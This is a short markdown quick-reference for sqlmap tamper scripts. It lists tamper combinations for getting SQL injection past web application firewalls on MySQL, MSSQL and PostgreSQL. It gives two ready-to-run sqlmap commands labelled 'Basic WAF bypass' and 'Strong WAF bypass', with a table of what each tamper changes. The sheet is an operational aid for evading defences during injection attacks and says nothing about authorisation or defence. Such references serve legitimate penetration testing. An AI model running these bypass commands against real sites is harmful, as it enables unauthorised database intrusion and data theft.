# tamper Script Quick-Reference Table
## Quick tamper Selection

| Target database | Recommended tamper combination |
|-----------|------------------|
| MySQL (general) | `space2comment,between,randomcase` |
| MySQL (strong WAF) | `space2comment,equaltolike,greatest,halfversionedmorekeywords` |
| MSSQL | `space2comment,between,charencode` |
| PostgreSQL | `space2comment,between` |
| General encoding bypass | `charencode,chardoubleencode` |
| Inline comments | `versionedmorekeywords,halfversionedmorekeywords` |

```bash
# Basic WAF bypass
timeout 480 sqlmap -u 'URL' \
    --tamper=space2comment,between,randomcase \
    --random-agent --batch \
    2>&1 | tee /tmp/sqlmap_output.log

# Strong WAF bypass
timeout 480 sqlmap -u 'URL' \
    --tamper=space2comment,equaltolike,greatest,charencode \
    --random-agent --delay 1 --batch \
    2>&1 | tee /tmp/sqlmap_output.log
```

## Common tamper Script Descriptions

| tamper | Effect |
|--------|------|
| `space2comment` | space → `/**/` |
| `between` | `>` → `BETWEEN` |
| `randomcase` | randomizes keyword case |
| `equaltolike` | `=` → `LIKE` |
| `charencode` | URL-encodes characters |
| `chardoubleencode` | double URL-encodes characters |
| `greatest` | `>` → `GREATEST(x,y)` |
| `halfversionedmorekeywords` | MySQL inline comments |
| `apostrophenullencode` | `'` → `%00'` |
| `base64encode` | Base64-encodes the payload |
